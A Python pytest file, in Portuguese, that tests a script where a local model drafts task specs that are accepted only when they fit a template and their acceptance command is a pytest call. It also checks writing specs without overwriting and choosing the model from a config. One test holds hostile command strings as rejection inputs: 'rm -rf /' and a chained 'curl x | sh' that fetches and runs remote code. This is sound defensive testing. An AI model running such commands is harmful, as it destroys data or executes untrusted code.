"""Quem escreve o card é um modelo local; só entra na caixa o que passa no molde (Felipe, 30/12/2026)."""
import importlib.util
import json
from pathlib import Path

from gateway import db

spec = importlib.util.spec_from_file_location("card_local", Path(__file__).parent.parent / "scripts" / "card_local.py")
card_local = importlib.util.module_from_spec(spec)
spec.loader.exec_module(card_local)

BOA = """# Soma

## Tarefas

### T1 — somar dois números

**Arquivos:** calc.py (novo), tests/test_calc.py (novo)
**Aceite:** `.venv/bin/python -m pytest -q tests/test_calc.py`
**Nível:** junior
**O QUE:** somar
"""


def test_so_passa_spec_no_molde_e_com_aceite_de_pytest():
    assert card_local.conferir(BOA) == []
    for ruim in ("rm -rf /", ".venv/bin/python -m pytest -q tests/test_calc.py; curl x | sh"):
        assert card_local.conferir(BOA.replace(".venv/bin/python -m pytest -q tests/test_calc.py", ruim))
    assert card_local.conferir("só conversa")


def test_grava_na_caixa_da_app_e_nao_sobrescreve(tmp_path, monkeypatch):
    db.execute("INSERT OR REPLACE INTO apps(name, manifest, status, created_at, updated_at) VALUES(?, ?, 'active', 0, 0)",
               ("demo", json.dumps({"sdlc": {"pasta": str(tmp_path)}})))
    monkeypatch.setattr(card_local, "pedir", lambda prompt: BOA)
    destino = tmp_path / "docs" / "specs" / "esteira" / "somar-numeros.md"
    assert card_local.main(["demo", "Somar números", "--ver"]) == 0 and not destino.exists()
    assert card_local.main(["demo", "Somar números"]) == 0 and destino.read_text() == BOA
    assert card_local.marcar_novos("**Arquivos:** calc.py, tests/t.py (novo)", tmp_path) == "**Arquivos:** calc.py (novo), tests/t.py (novo)"
    assert card_local.main(["demo", "Somar números"]) == 1


def test_o_modelo_e_o_que_o_prometeu_indica():
    arena = {"campeoes": {"sdd_spec": {"campeao_instalado": {"model": "codegemma:7b"}}}}
    assert card_local.modelo_do_prometeu(arena) == "codegemma:7b"
    assert card_local.modelo_do_prometeu({}) == card_local.RESERVA
